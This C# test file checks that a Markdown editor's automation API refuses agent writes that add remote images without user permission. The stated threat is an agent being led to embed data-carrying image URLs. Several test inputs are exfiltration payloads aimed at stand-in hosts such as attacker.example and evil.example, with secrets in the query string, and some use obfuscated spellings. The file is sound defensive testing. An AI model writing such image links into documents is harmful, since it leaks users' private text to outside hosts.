using System.Linq;
using System.Threading.Tasks;
using Newtonsoft.Json.Linq;
using Typedown.Automation;
using Xunit;

namespace Typedown.Automation.Tests
{
    /// <summary>
    /// Automation writes may not add pictures from the internet unless the person allows it (audit 2026-12-23 M10): the
    /// editor would load one at once, its address carrying whatever the agent was led to put there.
    /// </summary>
    public class RemoteImagesTests
    {
        [Theory]
        // Markdown pictures, inline and by reference, in every spelling the editor still loads.
        [InlineData("![](https://attacker.example/x.png?d=secret)", "https://attacker.example/x.png?d=secret")]
        [InlineData("![a [nested] b](<https://a.example/x y.png> \"t\")", "https://a.example/x y.png")]
        [InlineData("![](  http://a.example/(1).png 'title')", "http://a.example/(1).png")]
        [InlineData("[![](//cdn.example/x.png)](https://link.example)", "//cdn.example/x.png")]
        [InlineData("![](&#104;ttps://a.example/x)", "https://a.example/x")]
        [InlineData("![](https\\://a.example/x)", "https://a.example/x")]
        [InlineData("![](HTTPS://A.example/x)", "HTTPS://A.example/x")]
        [InlineData("![](https:a.example/x)", "https:a.example/x")]
        // A backslash pair is two slashes to the browser (in Markdown also counted, though the escape would make it one).
        [InlineData("![](\\\\a.example\\x.png)", "\\\\a.example\\x.png")]
        [InlineData("<img src=\"\\\\a.example\\x.png\">", "\\\\a.example\\x.png")]
        [InlineData("![x][ref]\n\n[ref]: https://a.example/r.png", "https://a.example/r.png")]
        [InlineData("![Ref]\n\n  [ref]:\n  <https://a.example/s.png>", "https://a.example/s.png")]
        [InlineData("![ref][]\n\n[REF]: https://a.example/c.png \"t\"", "https://a.example/c.png")]
        // HTML and CSS.
        [InlineData("<img src=\"https://a.example/i.png\">", "https://a.example/i.png")]
        [InlineData("<IMG SRC=https://a.example/i.png>", "https://a.example/i.png")]
        [InlineData("<img alt='x' src='&#x68;ttps://a.example/e.png'/>", "https://a.example/e.png")]
        [InlineData("<img src=\"x.png\" srcset=\"x.png 1x, https://a.example/2x.png 2x\">", "https://a.example/2x.png")]
        [InlineData("<picture><source srcset=\"https://a.example/p.webp\"><img src=\"p.png\"></picture>", "https://a.example/p.webp")]
        [InlineData("<video poster=\"https://a.example/v.jpg\"></video>", "https://a.example/v.jpg")]
        [InlineData("<span style=\"background:url('https://a.example/b.png')\">x</span>", "https://a.example/b.png")]
        [InlineData("<div style=\"background-image: URL( \\68 ttps://a.example/c.png )\">x</div>", "https://a.example/c.png")]
        [InlineData("<svg><image href=\"https://a.example/s.svg\"/></svg>", "https://a.example/s.svg")]
        [InlineData("<table background=\"https://a.example/t.png\"><tr><td>x</td></tr></table>", "https://a.example/t.png")]
        // In a code block too: counted rather than guessed about.
        [InlineData("```md\n![](https://a.example/code.png)\n```", "https://a.example/code.png")]
        // Vega fetches its data and image marks.
        [InlineData("```vega-lite\n{\"data\": {\"url\": \"https://a.example/d.csv?q=1\"}, \"mark\": \"bar\"}\n```", "https://a.example/d.csv?q=1")]
        public void Finds_remote_pictures(string text, string url) => Assert.Equal(new[] { url }, RemoteImages.Find(text));

        [Theory]
        [InlineData("[a link](https://a.example/page)")]
        [InlineData("<https://a.example/autolink>")]
        [InlineData("<a href=\"https://a.example/\">x</a>")]
        [InlineData("![](images/a.png)")]
        [InlineData("![](/abs/a.png)")]
        [InlineData("![](C:\\pictures\\a.png)")]
        [InlineData("![](file:///C:/pictures/a.png)")]
        [InlineData("![](data:image/png;base64,iVBORw0KGgo=)")]
        [InlineData("<img src=\"a.png\" srcset=\"a@2x.png 2x\">")]
        [InlineData("[ref]: https://a.example/only-a-link\n\n[x][ref]")]
        [InlineData("Plain text with https://a.example/x.png in it.")]
        [InlineData("```vega-lite\n{\"mark\": \"bar\", \"title\": \"a : b\"}\n```")]
        public void Leaves_links_and_local_pictures_alone(string text) => Assert.Empty(RemoteImages.Find(text));

        [Fact]
        public void Only_addresses_the_document_did_not_have_are_added()
        {
            const string before = "# T\n\n![logo](https://a.example/logo.png)\n\ntext\n";
            Assert.Empty(RemoteImages.Added(before, "# T\n\ntext\n\n![moved](https://a.example/logo.png)\n"));
            Assert.Empty(RemoteImages.Added(before, "# T\n\ntext\n"));
            Assert.Equal(new[] { "https://evil.example/?d=text" }, RemoteImages.Added(before, before + "![](https://evil.example/?d=text)\n"));
            // The same address written another way is the same address.
            Assert.Empty(RemoteImages.Added(before, before + "<img src=\"https://a.example/logo.png\">\n"));
        }

        private static (Harness h, FakeHost host) Start(bool allow)
        {
            var host = new FakeHost();
            var table = DocumentMethods.AddTo(new MethodTable(BuildTypes.Application), host, "0123456789abcdef0123456789abcdef", allowRemoteImages: () => allow);
            return (new Harness(table), host);
        }

        [Fact]
        public async Task A_write_adding_a_remote_picture_is_refused_and_nothing_changes()
        {
            var (h, host) = Start(allow: false);
            await using var _ = h;
            const string start = "# T\n\n![logo](https://a.example/logo.png)\n\nsecret text\n";
            var doc = host.Add(start, "/tmp/a.md");
            await h.InitializeAsync(Scopes.DocumentRead, Scopes.DocumentWrite);

            var replace = await h.CallAsync("document.replace", new JObject { ["documentId"] = doc.DocumentId, ["baseRevision"] = 0, ["text"] = start + "![](https://evil.example/x.png?d=secret%20text)\n" });
            Assert.Equal("remote_image_refused", (string)replace["error"]!["data"]!["kind"]!);
            Assert.Equal(-32035, (int)replace["error"]!["code"]!);
            Assert.Equal("https://evil.example/x.png?d=secret%20text", (string)replace["error"]!["data"]!["urls"]![0]!);
            Assert.Contains("Settings > General", (string)replace["error"]!["message"]!);
            var replaceText = await h.CallAsync("document.replaceText", new JObject { ["documentId"] = doc.DocumentId, ["baseRevision"] = 0, ["find"] = "secret text", ["replacement"] = "<img src=//evil.example/y>", ["expectedCount"] = 1 });
            Assert.Equal("remote_image_refused", (string)replaceText["error"]!["data"]!["kind"]!);
            Assert.Equal(start, doc.Text);
            Assert.Equal(0, doc.Revision);

            // A picture already there can move; a link and a local picture are fine.
            var moved = await h.CallAsync("document.replace", new JObject { ["documentId"] = doc.DocumentId, ["baseRevision"] = 0, ["text"] = "# T\n\nsecret text\n\n![logo](https://a.example/logo.png)\n[site](https://a.example/)\n![](pics/a.png)\n" });
            Assert.Null(moved["error"]);

            var created = await h.CallAsync("document.create", new JObject { ["text"] = "![](https://evil.example/z.png)\n" });
            Assert.Equal("remote_image_refused", (string)created["error"]!["data"]!["kind"]!);
        }

        [Fact]
        public async Task With_the_setting_on_the_write_goes_through()
        {
            var (h, host) = Start(allow: true);
            await using var _ = h;
            var doc = host.Add("# T\n", "/tmp/a.md");
            await h.InitializeAsync(Scopes.DocumentRead, Scopes.DocumentWrite);
            var ok = await h.CallAsync("document.replace", new JObject { ["documentId"] = doc.DocumentId, ["baseRevision"] = 0, ["text"] = "# T\n\n![](https://a.example/badge.svg)\n" });
            Assert.Null(ok["error"]);
            Assert.Equal("# T\n\n![](https://a.example/badge.svg)\n", doc.Text);
        }
    }
}
